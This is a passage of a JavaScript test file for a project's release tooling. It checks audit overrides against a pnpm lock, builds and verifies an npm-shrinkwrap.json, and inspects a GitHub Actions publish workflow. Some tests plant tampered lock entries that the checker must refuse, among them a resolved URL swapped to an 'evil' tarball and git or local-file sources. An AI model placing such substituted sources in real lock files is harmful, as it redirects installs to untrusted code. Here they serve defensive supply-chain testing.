  const fixture = withAudit(makeMainCheckout(), { overrides: { ...AUDIT_OVERRIDES, 'hono@>=4.0.0 <4.12.25': '^4.12.25' } });
  const target = path.join(scratch(), 'out');
  moveModule(options({ ...fixture, first: fixture.audit }, makeTemplate(), target), quiet);
  assert.equal(JSON.parse(fs.readFileSync(path.join(target, 'package.json'), 'utf8')).pnpm.overrides['hono@>=4.0.0 <4.12.25'], undefined, 'hono is no package in the main lock\'s closure of foo, so the move did not copy it');
  const { list } = readOverrides(fs.readFileSync(path.join(target, 'audit-overrides.json'), 'utf8'), 'audit-overrides.json');
  const { broken } = auditCheck({ lock: installedLock(['parser', '4.5.7'], ['hono', '4.10.0']), overrides: list, semver });
  assert.deepEqual(broken.map((each) => `${each.name} ${each.version}`), ['hono 4.10.0']);
});

test('audit check: a key with a parent holds only that parent\'s dependency on the package', () => {
  const lock = lockWith('  under@1.0.0:\n    dependencies:\n      child: 2.0.0', '  other@1.0.0:\n    dependencies:\n      child: 1.0.0', '  child@2.0.0: {}', '  child@1.0.0: {}');
  const { broken } = auditCheck({ lock, overrides: [{ key: 'under>child@<2', value: '^2.1.0' }], semver });
  assert.deepEqual(broken.map((each) => `${each.name} ${each.version} under ${each.parent}`), [], 'under@1.0.0 has child 2.0.0, which the selector <2 does not apply to; other@1.0.0 is not the named parent');
  const bad = auditCheck({ lock: lockWith('  under@1.0.0:\n    dependencies:\n      child: 1.5.0', '  child@1.5.0: {}'), overrides: [{ key: 'under>child@<2', value: '^2.1.0' }], semver }).broken;
  assert.deepEqual(bad.map((each) => `${each.name} ${each.version} under ${each.parent}`), ['child 1.5.0 under under@1.0.0']);
});

test('audit check: an override value the check cannot judge is refused by name, not passed', () => {
  assert.throws(() => auditCheck({ lock: installedLock(['hono', '4.10.0']), overrides: [{ key: 'hono@<5', value: 'link:../hono' }], semver }), (error) => error instanceof PinRefusal && /value of the override "hono@<5".*"link:\.\.\/hono"/.test(error.message));
});

test('audit check: an installed prerelease an override names is judged, not passed over, and passes only when the override itself admits it', () => {
  const overrides = [{ key: 'parser@>=4.0.0 <4.5.5', value: '^4.5.5' }];
  const judged = (version, list = overrides) => checkTree({ packages: [{ name: 'parser', version }], edges: [], overrides: list, semver }).broken.map(brokenText);
  assert.deepEqual(judged('4.4.1-beta.1'), ['parser 4.4.1-beta.1 is installed, and the audit override "parser@>=4.0.0 <4.5.5": "^4.5.5" names it; no hold or pin of the offline proof put it there: the install resolved it']);
  assert.deepEqual(judged('4.5.6-beta.1'), [], 'a prerelease above the range the override names is not one it names');
  assert.equal(judged('4.5.6-beta.1', [{ key: 'parser', value: '^4.5.5' }]).length, 1, 'a bare override names every version, and ^4.5.5 does not admit a prerelease');
  assert.deepEqual(judged('4.5.6-beta.1', [{ key: 'parser', value: '^4.5.6-beta.0' }]), [], 'an override whose value names that prerelease admits it');
  assert.equal(checkTree({ packages: [], edges: [{ parent: { name: 'aws', version: '2.0.0-rc.1' }, name: 'parser', version: '4.4.0' }], overrides: [{ key: 'aws@<3>parser', value: '^4.5.5' }], semver }).broken.length, 1, 'a prerelease parent is inside the parent range too');
});

test('audit: the move writes the engine\'s full list, with the commit it was taken from, and says which overrides it copied and which it did not, and why', () => {
  const fixture = withAudit(makeMainCheckout());
  const said = [];
  const target = path.join(scratch(), 'out');
  moveModule(options({ ...fixture, first: fixture.audit }, makeTemplate(), target), (line) => said.push(line));
  const data = JSON.parse(fs.readFileSync(path.join(target, 'audit-overrides.json'), 'utf8'));
  assert.equal(data.takenFrom, `the root package.json of listen-fire at ${fixture.audit}`);
  assert.deepEqual(data.overrides, AUDIT_OVERRIDES, 'every override, not only the ones the module\'s closure reaches');
  assert.ok(said.some((line) => /not copied: "unrelated@<1": "\^1" \(no package named unrelated is in the lock's closure of this module\)/.test(line)), said.join('\n'));
  assert.ok(said.some((line) => /not copied: "kitdev@<2": "\^2"/.test(line)));
  assert.ok(said.some((line) => /audit-overrides\.json holds all 7 audit overrides/.test(line)), said.join('\n'));
});

test('audit: a written repository checks its own install against its own list, with no engine checkout and no other repository', () => {
  const fixture = withAudit(makeMainCheckout());
  const written = path.join(scratch(), 'out');
  moveModule(options({ ...fixture, first: fixture.audit }, makeTemplate(), written), quiet);
  const target = fs.realpathSync(written);
  // The install's semver, as pnpm's hoisting leaves it in the written repository.
  fs.mkdirSync(path.join(target, 'node_modules/.pnpm/semver@7.9.9/node_modules'), { recursive: true });
  fs.symlinkSync(path.dirname(createRequire(import.meta.url).resolve('semver/package.json', { paths: [path.resolve(here, '../..'), path.resolve(here, '../../node_modules/.pnpm/node_modules')] })), path.join(target, 'node_modules/.pnpm/semver@7.9.9/node_modules/semver'));
  const check = (lock) => {
    put(target, 'pnpm-lock.yaml', lock);
    return spawnSync(process.execPath, [path.join(target, 'scripts/audit-overrides.mjs'), 'check', '--overrides', path.join(target, 'audit-overrides.json'), '--lock', path.join(target, 'pnpm-lock.yaml'), '--root', target], { cwd: target, encoding: 'utf8' });
  };
  const bad = check(installedLock(['parser', '4.4.0']));
  assert.equal(bad.status, 1, bad.stdout + bad.stderr);
  assert.match(bad.stderr, /parser 4\.4\.0 is installed, and the audit override "parser@>=4\.0\.0 <4\.5\.5": "\^4\.5\.5" names it/);
  assert.match(bad.stdout, new RegExp(`7 audit overrides, taken from the root package.json of listen-fire at ${fixture.audit}`));
  const good = check(installedLock(['parser', '4.5.7']));
  assert.equal(good.status, 0, good.stdout + good.stderr);
  assert.match(good.stdout, /every installed package an audit override names is inside it \(7 overrides\)/);
});

// ---- a process module publishes npm's fixed list of what it installs --------

const SRI = (letter) => `sha512-${letter.repeat(86)}==`;
// A test that needs npm says so by name when it finds none.
const NO_NPM = spawnSync('npm', ['--version'], { encoding: 'utf8' }).status !== 0 && 'npm is not on PATH here, so this test cannot run npm';
const SHRINK_LOCK = `lockfileVersion: '9.0'

importers:

  modules/procy:
    dependencies:
      '@listen-fire/module-runtime':
        specifier: ^0.12.9
        version: 0.12.9
      aws:
        specifier: 1.0.0
        version: 1.0.0(peer@1.0.0)
      cjs:
        specifier: npm:real@1.0.0
        version: real@1.0.0
    optionalDependencies:
      fsx:
        specifier: ^2.0.0
        version: 2.0.1
    devDependencies:
      '@listen-fire/engine':
        specifier: 0.18.0
        version: 0.18.0
      jest:
        specifier: 29.7.0
        version: 29.7.0

packages:

  '@listen-fire/engine@0.18.0':
    resolution: {integrity: ${SRI('i')}}

  ws@8.0.0:
    resolution: {integrity: ${SRI('j')}}

  '@listen-fire/module-runtime@0.12.9':
    resolution: {integrity: ${SRI('a')}}
    engines: {node: '>=20'}

  aws@1.0.0:
    resolution: {integrity: ${SRI('b')}}
    peerDependencies:
      peer: ^1.0.0

  peer@1.0.0:
    resolution: {integrity: ${SRI('c')}}

  shared@1.0.0:
    resolution: {integrity: ${SRI('d')}}

  shared@2.0.0:
    resolution: {integrity: ${SRI('e')}}
    requiresBuild: true

  real@1.0.0:
    resolution: {integrity: ${SRI('f')}}

  fsx@2.0.1:
    resolution: {integrity: ${SRI('g')}}
    engines: {node: '>=14'}
    cpu: [arm64]
    os: [darwin]

  jest@29.7.0:
    resolution: {integrity: ${SRI('h')}}

snapshots:

  '@listen-fire/engine@0.18.0':
    dependencies:
      shared: 1.0.0
      ws: 8.0.0

  ws@8.0.0: {}

  '@listen-fire/module-runtime@0.12.9':
    dependencies:
      shared: 1.0.0

  aws@1.0.0(peer@1.0.0):
    dependencies:
      peer: 1.0.0
      shared: 2.0.0

  peer@1.0.0: {}

  shared@1.0.0: {}

  shared@2.0.0: {}

  real@1.0.0: {}

  fsx@2.0.1: {}

  jest@29.7.0:
    dependencies:
      shared: 2.0.0
`;
const SHRINK_MANIFEST = { name: '@listen-fire/procy', lfNode: { reachesAnyHost: true }, version: '0.12.8', license: 'Apache-2.0', dependencies: { '@listen-fire/module-runtime': '^0.12.9', aws: '1.0.0', cjs: 'npm:real@1.0.0' }, optionalDependencies: { fsx: '^2.0.0' }, peerDependencies: { '@listen-fire/engine': '>=0.12.0 <1.0.0' }, devDependencies: { jest: '29.7.0' } };
const shrinkOf = (lock = SHRINK_LOCK, extra = {}) => makeShrinkwrap({ lock: readFullLock(lock), importer: 'modules/procy', manifest: SHRINK_MANIFEST, ...extra });
const realSemver = () => loadSemver(path.resolve(here, '../..'));

test('shrinkwrap: it lists the runtime packages of the lock, each at the nearest place that gives every package the version that asked for it, with the registry address and the checksum', () => {
  const { shrinkwrap } = shrinkOf();
  assert.deepEqual(Object.keys(shrinkwrap.packages), ['', 'node_modules/@listen-fire/engine', 'node_modules/@listen-fire/module-runtime', 'node_modules/aws', 'node_modules/aws/node_modules/shared', 'node_modules/cjs', 'node_modules/fsx', 'node_modules/peer', 'node_modules/shared', 'node_modules/ws']);
  assert.equal(shrinkwrap.lockfileVersion, 3);
  const at = shrinkwrap.packages;
  assert.deepEqual(at['node_modules/aws'], { version: '1.0.0', resolved: 'https://registry.npmjs.org/aws/-/aws-1.0.0.tgz', integrity: SRI('b'), dependencies: { peer: '1.0.0', shared: '2.0.0' } });
  assert.equal(at['node_modules/shared'].version, '1.0.0', 'the first package to ask for shared, the module runtime, is served at the top');
  assert.equal(at['node_modules/aws/node_modules/shared'].version, '2.0.0', 'aws asks for the other version, so it nests under aws');
  assert.equal(at['node_modules/aws/node_modules/shared'].hasInstallScript, true);
  assert.equal(at['node_modules/@listen-fire/module-runtime'].resolved, 'https://registry.npmjs.org/@listen-fire/module-runtime/-/module-runtime-0.12.9.tgz');
  assert.deepEqual(at['node_modules/@listen-fire/module-runtime'].engines, { node: '>=20' });
  assert.deepEqual(at['node_modules/cjs'], { name: 'real', version: '1.0.0', resolved: 'https://registry.npmjs.org/real/-/real-1.0.0.tgz', integrity: SRI('f') }, 'an alias is listed under the name the module gave it, naming the package it is');
  assert.deepEqual(at['node_modules/fsx'], { version: '2.0.1', resolved: 'https://registry.npmjs.org/fsx/-/fsx-2.0.1.tgz', integrity: SRI('g'), cpu: ['arm64'], os: ['darwin'], engines: { node: '>=14' }, optional: true }, 'an optional package says so, with the system it is for');
  assert.deepEqual(at['node_modules/@listen-fire/engine'], { version: '0.18.0', resolved: 'https://registry.npmjs.org/@listen-fire/engine/-/engine-0.18.0.tgz', integrity: SRI('i'), peer: true, dependencies: { shared: '1.0.0', ws: '8.0.0' } }, 'npm installs the module\'s peer, so the list holds it, with the version the importer gives it (a development package to pnpm)');
  assert.equal(at['node_modules/ws'].peer, true, 'a package only the peer reaches is a peer too');
  assert.equal(at['node_modules/shared'].peer, undefined, 'a package the module reaches without its peer is not one');
  assert.deepEqual(at[''], { name: '@listen-fire/procy', version: '0.12.8', license: 'Apache-2.0', dependencies: SHRINK_MANIFEST.dependencies, optionalDependencies: SHRINK_MANIFEST.optionalDependencies, peerDependencies: SHRINK_MANIFEST.peerDependencies });
});

test('shrinkwrap: a development package is not listed, and the file is the same text every time', () => {
  const { shrinkwrap } = shrinkOf();
  assert.ok(!Object.keys(shrinkwrap.packages).some((at) => at.endsWith('jest')), 'jest is a development dependency of the module');
  assert.ok(!JSON.stringify(shrinkwrap).includes('"dev"'));
  assert.equal(JSON.stringify(shrinkOf().shrinkwrap), JSON.stringify(shrinkwrap));
});

test('shrinkwrap: what it lists passes its own check, and the check finds each fault by name', () => {
  const { shrinkwrap } = shrinkOf();
  const semver = realSemver();
  assert.deepEqual(checkShrinkwrap({ shrinkwrap, packageJson: SHRINK_MANIFEST, semver }), []);
  const mutated = (change) => {
    const copy = structuredClone(shrinkwrap);
    change(copy.packages);
    return checkShrinkwrap({ shrinkwrap: copy, packageJson: SHRINK_MANIFEST, semver });
  };
  assert.match(mutated((p) => delete p['node_modules/aws'].integrity).join('\n'), /aws 1\.0\.0 \(node_modules\/aws\) has no integrity value/);
  assert.match(mutated((p) => (p['node_modules/aws'].integrity = 'sha1-abc')).join('\n'), /aws 1\.0\.0 .* has no integrity value/);
  assert.match(mutated((p) => (p['node_modules/aws'].resolved = 'git+ssh://git@github.com/x/aws.git#abc')).join('\n'), /aws 1\.0\.0 .* comes from git\+ssh:\/\/git@github\.com\/x\/aws\.git#abc, not from https:\/\/registry\.npmjs\.org\//);
  assert.match(mutated((p) => (p['node_modules/aws'].resolved = 'file:../aws.tgz')).join('\n'), /comes from file:\.\.\/aws\.tgz/);
  assert.match(mutated((p) => (p['node_modules/aws'].dev = true)).join('\n'), /aws 1\.0\.0 .* is a development package/);
  assert.match(mutated((p) => (p['node_modules/aws'] = { link: true, resolved: '../aws' })).join('\n'), /is a link to a folder/);
  assert.match(mutated((p) => (p[''].devDependencies = { jest: '29.7.0' })).join('\n'), /root entry lists devDependencies \(jest\)/);
  assert.match(mutated((p) => (p[''].dependencies.aws = '1.0.1')).join('\n'), /root entry's dependencies gives aws as "1\.0\.1" and package\.json declares "1\.0\.0"/);
  assert.match(mutated((p) => delete p[''].optionalDependencies).join('\n'), /root entry's optionalDependencies gives fsx as null and package\.json declares "\^2\.0\.0"/, 'a field the root entry lacks is a disagreement too');
  assert.match(mutated((p) => (p[''].version = '0.12.9')).join('\n'), /the root entry gives version "0\.12\.9" and package\.json gives "0\.12\.8"/);
  assert.match(mutated((p) => (p['node_modules/aws'].resolved = 'https://registry.npmjs.org/evil/-/evil-1.0.0.tgz')).join('\n'), /aws 1\.0\.0 .* comes from https:\/\/registry\.npmjs\.org\/evil\/-\/evil-1\.0\.0\.tgz, which is not the registry's file of aws 1\.0\.0/);
  assert.match(mutated((p) => (p['node_modules/aws'].integrity = 'sha512-abc')).join('\n'), /aws 1\.0\.0 .* has no integrity value/, 'a sha512 value is 88 characters');
  assert.match(checkShrinkwrap({ shrinkwrap, packageJson: { ...SHRINK_MANIFEST, bundleDependencies: ['aws'] }, semver }).join('\n'), /package\.json gives bundleDependencies \(aws\): a bundled package is not in the list/);
  assert.match(mutated((p) => (p['node_modules/aws'].version = '0.9.0')).join('\n'), /package\.json declares aws "1\.0\.0", and the shrinkwrap places aws 0\.9\.0/);
  assert.match(mutated((p) => delete p['node_modules/@listen-fire/module-runtime']).join('\n'), /package\.json declares @listen-fire\/module-runtime "\^0\.12\.9", and the shrinkwrap places no @listen-fire\/module-runtime/);
});

test('shrinkwrap: a peer the module marks optional is not listed (npm installs none), and a peer the importer gives no version of is refused by name', () => {
  const optional = makeShrinkwrap({ lock: readFullLock(SHRINK_LOCK), importer: 'modules/procy', manifest: { ...SHRINK_MANIFEST, peerDependenciesMeta: { '@listen-fire/engine': { optional: true } } } }).shrinkwrap;
  assert.ok(!Object.keys(optional.packages).some((at) => at.endsWith('@listen-fire/engine') || at.endsWith('/ws')));
  pinRefusal(() => makeShrinkwrap({ lock: readFullLock(SHRINK_LOCK), importer: 'modules/procy', manifest: { ...SHRINK_MANIFEST, peerDependencies: { '@listen-fire/engine-contracts': '>=0.12.0 <1.0.0' } } }), /@listen-fire\/procy declares @listen-fire\/engine-contracts as a peer dependency, which npm installs with it, and pnpm-lock\.yaml's importer modules\/procy gives no version/);
});

test('shrinkwrap: a peer the list pins outside the range the module declares for it is refused by name; a missing peer too; an optional peer that is not listed passes', () => {
  const { shrinkwrap } = shrinkOf();
  const semver = realSemver();
  const found = (change, packageJson = SHRINK_MANIFEST) => {
    const copy = structuredClone(shrinkwrap);
    change(copy.packages);
    return checkShrinkwrap({ shrinkwrap: copy, packageJson, semver }).join('\n');
  };
  assert.match(found((p) => (p['node_modules/@listen-fire/engine'].version = '1.2.0')), /package\.json declares the peer @listen-fire\/engine ">=0\.12\.0 <1\.0\.0", and the shrinkwrap places @listen-fire\/engine 1\.2\.0/);
  assert.match(found((p) => delete p['node_modules/@listen-fire/engine']), /package\.json declares the peer @listen-fire\/engine ">=0\.12\.0 <1\.0\.0", and the shrinkwrap places no @listen-fire\/engine at node_modules\/@listen-fire\/engine/);
  const optional = { ...SHRINK_MANIFEST, peerDependenciesMeta: { '@listen-fire/engine': { optional: true } } };
  assert.equal(found((p) => delete p['node_modules/@listen-fire/engine'], optional), '');
  assert.match(found((p) => (p['node_modules/@listen-fire/engine'].version = '1.2.0'), optional), /declares the peer @listen-fire\/engine/, 'an optional peer that is listed is held to its range');
});

test('shrinkwrap: a package from git, a folder or a web address, or with no checksum, in the lock is refused by name, not written', () => {
  const swap = (from, to) => SHRINK_LOCK.replace(from, to);
  pinRefusal(() => shrinkOf(swap(`resolution: {integrity: ${SRI('b')}}`, 'resolution: {commit: abc, repo: https://github.com/x/aws, type: git}')), /aws@1\.0\.0 .*comes from a git/);
  pinRefusal(() => shrinkOf(swap(`resolution: {integrity: ${SRI('b')}}`, 'resolution: {tarball: https://example.com/aws.tgz}')), /aws@1\.0\.0 .*comes from https:\/\/example\.com\/aws\.tgz, not the npm registry/);
  pinRefusal(() => shrinkOf(swap(`  aws@1.0.0:\n    resolution: {integrity: ${SRI('b')}}`, '  aws@1.0.0:\n    engines: {node: ">=1"}')), /aws@1\.0\.0 .*has no integrity value/);
  pinRefusal(() => shrinkOf(swap('version: 0.12.9', 'version: link:../../packages/module-runtime')), /"link:..\/..\/packages\/module-runtime" in pnpm-lock\.yaml, a link to a folder of the main repository/);
});

test('shrinkwrap: a package that is a local tarball is refused, except in the offline proof, which writes it under the registry\'s address and names it', () => {
  const lock = SHRINK_LOCK.replace(`resolution: {integrity: ${SRI('a')}}`, `resolution: {integrity: ${SRI('a')}, tarball: file:../tarballs/module-runtime-0.12.9.tgz}`);
  pinRefusal(() => shrinkOf(lock), /@listen-fire\/module-runtime@0\.12\.9 .*comes from file:\.\.\/tarballs\/module-runtime-0\.12\.9\.tgz, a file packed on this machine, which the registry does not hold and the release's gate could not fetch/);
  const { shrinkwrap, standIns } = shrinkOf(lock, { offline: true });
  assert.equal(shrinkwrap.packages['node_modules/@listen-fire/module-runtime'].resolved, 'https://registry.npmjs.org/@listen-fire/module-runtime/-/module-runtime-0.12.9.tgz');
  assert.equal(standIns.length, 1);
  assert.match(standIns[0], /@listen-fire\/module-runtime@0\.12\.9: the checksum is that of the tarball packed from the engine checkout/);
});

test('shrinkwrap: a tarball dependency that carries a peer suffix, as the offline install writes it, is found by its key', () => {
  const tgz = 'file:../../tarballs/module-runtime-0.12.9.tgz';
  const peerTgz = 'file:../../tarballs/contracts-0.18.0.tgz';
  const lock = `lockfileVersion: '9.0'

importers:

  modules/procy:
    dependencies:
      '@listen-fire/module-runtime':
        specifier: file:/tarballs/module-runtime-0.12.9.tgz
        version: ${tgz}(@listen-fire/contracts@${peerTgz})

packages:

  '@listen-fire/module-runtime@${tgz}':
    resolution: {integrity: ${SRI('a')}, tarball: ${tgz}}
    version: 0.12.9

  '@listen-fire/contracts@${peerTgz}':
    resolution: {integrity: ${SRI('b')}, tarball: ${peerTgz}}
    version: 0.18.0

snapshots:

  '@listen-fire/module-runtime@${tgz}(@listen-fire/contracts@${peerTgz})':
    dependencies:
      '@listen-fire/contracts': ${peerTgz}

  '@listen-fire/contracts@${peerTgz}': {}
`;
  const { shrinkwrap, standIns } = makeShrinkwrap({ lock: readFullLock(lock), importer: 'modules/procy', manifest: { name: 'x', version: '1.0.0', dependencies: { '@listen-fire/module-runtime': '^0.12.9' } }, offline: true });
  assert.deepEqual(Object.keys(shrinkwrap.packages), ['', 'node_modules/@listen-fire/contracts', 'node_modules/@listen-fire/module-runtime']);
  assert.equal(shrinkwrap.packages['node_modules/@listen-fire/module-runtime'].version, '0.12.9');
  assert.deepEqual(shrinkwrap.packages['node_modules/@listen-fire/module-runtime'].dependencies, { '@listen-fire/contracts': '0.18.0' });
  assert.equal(standIns.length, 2);
});

test('shrinkwrap: the one made for a process module carries the versions the install chose under the engine\'s audit overrides, and the check of the overrides reads the shrinkwrap too', () => {
  const lock = SHRINK_LOCK.replaceAll('shared@2.0.0', 'shared@1.4.9').replaceAll('shared: 2.0.0', 'shared: 1.4.9');
  const overrides = [{ key: 'shared@>=1.0.0 <1.5.0', value: '^1.5.0' }];
  const { shrinkwrap } = shrinkOf(lock);
  const { broken } = checkShrinkwrapPackages({ shrinkwrap, overrides, semver: realSemver() });
  assert.deepEqual(broken.map((each) => `${each.name} ${each.version}`), ['shared 1.0.0', 'shared 1.4.9'], 'an install that kept an unpatched version would publish it');
  const patched = SHRINK_LOCK.replaceAll('shared@2.0.0', 'shared@1.5.2').replaceAll('shared: 2.0.0', 'shared: 1.5.2').replaceAll('shared@1.0.0', 'shared@1.6.0').replaceAll('shared: 1.0.0', 'shared: 1.6.0');
  assert.deepEqual(checkShrinkwrapPackages({ shrinkwrap: shrinkOf(patched).shrinkwrap, overrides, semver: realSemver() }).broken, []);
});

test('shrinkwrap: npm reads the file as one consistent tree, peers included (npm ls, no network, a scratch home): the file agrees with itself, which proves no install', { skip: NO_NPM }, () => {
  const root = fs.realpathSync(scratch());
  const { shrinkwrap } = shrinkOf();
  put(root, 'npm-shrinkwrap.json', JSON.stringify(shrinkwrap, null, 2));
  put(root, 'package.json', JSON.stringify({ ...SHRINK_MANIFEST, devDependencies: undefined }));
  const ls = spawnSync('npm', ['ls', '--package-lock-only', '--omit=dev', '--all'], { cwd: root, encoding: 'utf8', env: { ...process.env, HOME: root, npm_config_userconfig: path.join(root, 'npmrc'), npm_config_globalconfig: path.join(root, 'npmrc-global'), npm_config_cache: path.join(root, 'cache'), npm_config_offline: 'true' } });
  assert.equal(ls.status, 0, ls.stdout + ls.stderr);
  assert.match(ls.stdout, /aws@1\.0\.0/);
  assert.match(ls.stdout, /shared@2\.0\.0/);
  assert.match(ls.stdout, /@listen-fire\/engine@0\.18\.0/, 'the peer is in the tree npm reads');
  // Without the peer in the list, npm finds the module's peer edge unmet.
  const noPeer = structuredClone(shrinkwrap);
  delete noPeer.packages['node_modules/@listen-fire/engine'];
  put(root, 'npm-shrinkwrap.json', JSON.stringify(noPeer, null, 2));
  assert.notEqual(spawnSync('npm', ['ls', '--package-lock-only', '--omit=dev', '--all'], { cwd: root, encoding: 'utf8', env: { ...process.env, HOME: root, npm_config_userconfig: path.join(root, 'npmrc'), npm_config_globalconfig: path.join(root, 'npmrc-global'), npm_config_cache: path.join(root, 'cache'), npm_config_offline: 'true' } }).status, 0);
  // The same command refuses a tree that is not consistent: the version aws asked for is not there.
  const broken = structuredClone(shrinkwrap);
  broken.packages['node_modules/aws'].dependencies.shared = '3.0.0';
  put(root, 'npm-shrinkwrap.json', JSON.stringify(broken, null, 2));
  assert.notEqual(spawnSync('npm', ['ls', '--package-lock-only', '--omit=dev', '--all'], { cwd: root, encoding: 'utf8', env: { ...process.env, HOME: root, npm_config_userconfig: path.join(root, 'npmrc'), npm_config_globalconfig: path.join(root, 'npmrc-global'), npm_config_cache: path.join(root, 'cache'), npm_config_offline: 'true' } }).status, 0);
});

test('make-shrinkwrap.mjs --lock: writes npm-shrinkwrap.json beside the package file from the lock file, says how many packages and peers and that it is the lock file the tests ran on, and is not refused in GitHub Actions', () => {
  const root = fs.realpathSync(scratch());
  for (const file of ['make-shrinkwrap.mjs', 'load-semver.mjs', 'audit-overrides.mjs', 'closure-overrides.mjs', 'install-matches-shrinkwrap.mjs']) put(root, `scripts/${file}`, fs.readFileSync(path.join(here, file), 'utf8'));
  put(root, 'audit-overrides.json', JSON.stringify({ takenFrom: 'a commit', overrides: {} }));
  put(root, 'modules/procy/package.json', JSON.stringify(SHRINK_MANIFEST));
  put(root, 'pnpm-lock.yaml', SHRINK_LOCK);
  fs.mkdirSync(path.join(root, 'node_modules/.pnpm/semver@7.9.9/node_modules'), { recursive: true });
  fs.symlinkSync(path.dirname(createRequire(import.meta.url).resolve('semver/package.json', { paths: [path.resolve(here, '../..'), path.resolve(here, '../../node_modules/.pnpm/node_modules')] })), path.join(root, 'node_modules/.pnpm/semver@7.9.9/node_modules/semver'));
  const run = (env = {}) => spawnSync(process.execPath, [path.join(root, 'scripts/make-shrinkwrap.mjs'), path.join(root, 'modules/procy'), '--lock', path.join(root, 'pnpm-lock.yaml')], { cwd: root, encoding: 'utf8', env: { ...process.env, ...env } });
  const ran = run();
  assert.equal(ran.status, 0, ran.stderr);
  assert.match(ran.stdout, /wrote modules\/procy\/npm-shrinkwrap\.json: 9 packages of @listen-fire\/procy 0\.12\.8 \(2 of them peers\), each with a sha512 checksum .*made by .*pnpm-lock\.yaml, by this script \(the lock file the module's tests ran on\)/);
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(root, 'modules/procy/npm-shrinkwrap.json'), 'utf8')), shrinkOf().shrinkwrap);
  // Through a link to the repository, as a shell's /var is to /private/var.
  const alias = path.join(scratch(), 'alias');
  fs.symlinkSync(root, alias);
  const linked = spawnSync(process.execPath, [path.join(alias, 'scripts/make-shrinkwrap.mjs'), path.join(alias, 'modules/procy'), '--lock', path.join(alias, 'pnpm-lock.yaml')], { cwd: alias, encoding: 'utf8' });
  assert.equal(linked.status, 0, linked.stderr);
  // A release makes its list this way, in GitHub Actions: the tree its tests ran on.
  const inActions = run({ GITHUB_ACTIONS: 'true' });
  assert.equal(inActions.status, 0, inActions.stderr);
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(root, 'modules/procy/npm-shrinkwrap.json'), 'utf8')), shrinkOf().shrinkwrap);
  const noMode = spawnSync(process.execPath, [path.join(root, 'scripts/make-shrinkwrap.mjs'), path.join(root, 'modules/procy')], { cwd: root, encoding: 'utf8' });
  assert.equal(noMode.status, 1);
  assert.match(noMode.stderr, /usage: .*--lock .*\n.*--npm/, 'no list is made without saying which way');
  fs.rmSync(path.join(root, 'audit-overrides.json'));
  const noAudit = run();
  assert.equal(noAudit.status, 1);
  assert.match(noAudit.stderr, /audit-overrides\.json, the engine's audit overrides .*found none/);
  put(root, 'audit-overrides.json', JSON.stringify({ takenFrom: 'a commit', overrides: {} }));
  put(root, 'pnpm-lock.yaml', SHRINK_LOCK.replace(`resolution: {integrity: ${SRI('b')}}`, 'resolution: {commit: abc, repo: https://github.com/x/aws, type: git}'));
  const refused = run();
  assert.equal(refused.status, 1);
  assert.match(refused.stderr, /aws@1\.0\.0 .*comes from a git/);
  // A package packed on this machine is no file the gate could fetch from the registry: outside the offline proof it is refused by name.
  put(root, 'pnpm-lock.yaml', SHRINK_LOCK.replace(`resolution: {integrity: ${SRI('b')}}`, 'resolution: {tarball: file:../packed/aws-1.0.0.tgz}'));
  for (const env of [{}, { GITHUB_ACTIONS: 'true' }]) {
    const local = run(env);
    assert.equal(local.status, 1);
    assert.match(local.stderr, /aws@1\.0\.0 \(.*\) comes from file:\.\.\/packed\/aws-1\.0\.0\.tgz, a file packed on this machine, which the registry does not hold and the release's gate could not fetch/);
  }
});

test('a process module\'s package file names the new repository, which the provenance statement of its release must match', () => {
  const pkgOf = (target) => JSON.parse(fs.readFileSync(path.join(target, 'modules/procy/package.json'), 'utf8'));
  assert.deepEqual(pkgOf(moveProcess(makeProcessCheckout())).repository, { type: 'git', url: 'https://github.com/listen-fire/procy.git', directory: 'modules/procy' });
  assert.deepEqual(pkgOf(moveProcess(makeProcessCheckout(), { repository: 'https://github.com/acme/procy-module.git' })).repository, { type: 'git', url: 'https://github.com/acme/procy-module.git', directory: 'modules/procy' }, 'the old repository\'s address is gone');
});

test('the release workflow of a process module asks npm for provenance in the job that publishes, with the token that signs it, and says how the tarball holds the shrinkwrap', () => {
  const workflow = fs.readFileSync(path.join(moveProcess(makeProcessCheckout()), '.github/workflows/publish.yml'), 'utf8');
  const publish = workflow.slice(workflow.indexOf('\n  publish:'));
  assert.match(publish, /id-token: write/);
  assert.match(publish, /npm_config_provenance: "true"/);
  assert.ok(!workflow.slice(workflow.indexOf('\njobs:'), workflow.indexOf('\n  publish:')).includes('npm_config_provenance'), 'the check job publishes nothing and asks for no statement');
  assert.match(workflow, /npm-shrinkwrap\.json, the list of every package listen-fire add installs for\n# the package, peers included, from the committed pnpm-lock\.yaml/);
});

const jobOf = (workflow, name) => {
  const start = workflow.indexOf(`\n  ${name}:\n`);
  const next = workflow.slice(start + 1).search(/\n  [a-z]+:\n/);
  return next < 0 ? workflow.slice(start) : workflow.slice(start, start + 1 + next);
};
const codeOf = (text) => text.split('\n').filter((line) => !/^\s*#/.test(line)).join('\n');

test('the release workflow of a process module: the test job tests and packs; the verify job, in a fresh checkout with nothing installed, makes the list from the committed lock, judges the packed file and installs it, before it uploads anything; publish takes the file from verify', () => {
  const target = moveProcess(makeProcessCheckout());
  const workflow = fs.readFileSync(path.join(target, '.github/workflows/publish.yml'), 'utf8');
  assert.deepEqual([...codeOf(workflow.slice(workflow.indexOf('\njobs:'))).matchAll(/^  ([a-z]+):$/gm)].map((match) => match[1]), ['test', 'verify', 'publish']);
  const testJob = codeOf(jobOf(workflow, 'test'));
  const verify = codeOf(jobOf(workflow, 'verify'));
  const publish = codeOf(jobOf(workflow, 'publish'));
  const stepsOf = (job) => job.split('\n      - ').slice(1);
  const testSteps = stepsOf(testJob);
  const tested = testSteps.findIndex((step) => /run: scripts\/check-module\.sh "\$FOLDER"/.test(step));
  const uploadTested = testSteps.findIndex((step) => /uses: actions\/upload-artifact@[0-9a-f]{40} # v4\.6\.2[\s\S]*name: tested[\s\S]*path: \.checked\/\*\.tgz/.test(step));
  assert.ok(tested >= 0 && uploadTested > tested, `the test job tests, then uploads the packed file: ${tested}, ${uploadTested}`);
  assert.ok(!/install-matches-shrinkwrap|GITHUB_OUTPUT[\s\S]*sha512|gate_sha512|id-token/.test(testJob), 'the test job hands on no verdict and no checksum');

  assert.match(verify, /needs: test\n/);
  assert.match(verify, /permissions:\n      contents: read\n    outputs:/, 'the verify job holds read only');
  assert.ok(!/id-token|environment:|secrets\.|cache:|pnpm|corepack|npx|\bnpm\s+(install|i|ci|add|exec)\b|check-module\.sh/.test(verify), `the verify job installs nothing of the repository's, sets up no package manager and no cache:\n${verify}`);
  const verifySteps = stepsOf(verify);
